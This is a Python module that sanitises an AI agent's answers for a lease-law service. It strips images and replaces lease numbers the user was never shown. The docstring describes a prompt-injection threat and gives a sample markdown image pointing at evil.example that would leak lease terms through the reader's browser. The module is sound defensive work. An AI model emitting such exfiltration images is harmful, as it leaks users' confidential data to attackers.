"""The agent's answer checked in code before anyone shows it: its images and the
leases it names.

**Images.** The answer is markdown. A page that renders it loads every image at once,
without a click: an injection that got the model to write
`![](https://evil.example/?d=<the lease's terms>)` would have the lawyer's own browser send those terms out. The agent
has no tool that reaches the network; such an image would be its only way out, so
every image goes, whatever its address: markdown and HTML. A link stays: it needs a
click, the lawyer sees where it leads, and the agent may cite a law by its address.

The stream of `/ask/stream` is cleaned a line at a time (`loop.Lines`); a page should
still render markdown only from the final answer (`done`).

**Leases.** Every `lease_…` the answer names must be one the user's search shows (the
restricted ones too: their existence is no secret within the entity) or one the user
named in the conversation. Any other is replaced: a lease of another entity would
tell the user it exists, and a number the model made up would send the lawyer after
a lease that is not there. Neither should reach an answer, since the tools never
show such leases; this catches a bug of access or a made-up number. Only the form of
the registry is caught, in any case ("Lease_1"): "lease 56855" or "договір № 56855"
passes, since the user cannot know the numbers of the leases hidden from her and no
rule tells such a number from an amount.
"""

import re

IMAGE = re.compile(r"!\[[^\]\n]*\]\([^)\n]*\)|<img\b[^>]*>", re.IGNORECASE)
REMOVED = "[зображення видалено]"
LEASE = re.compile(r"\blease_\d+\b", re.IGNORECASE)
UNKNOWN = "[невідомий договір]"


def strip_images(text: str) -> tuple[str, list[str]]:
    """The text without images, and the images taken out."""
    removed = [m.group() for m in IMAGE.finditer(text)]
    return IMAGE.sub(REMOVED, text), removed


def leases(text: str) -> set[str]:
    """The leases the text names, as the registry writes them."""
    return {m.lower() for m in LEASE.findall(text)}


def unknown_leases(text: str, allowed: set[str]) -> tuple[str, list[str]]:
    """The text with every lease not in `allowed` replaced, and those leases."""
    unknown = sorted(leases(text) - allowed)

    def replace(m: re.Match) -> str:
        return m.group() if m.group().lower() in allowed else UNKNOWN

    return LEASE.sub(replace, text), unknown
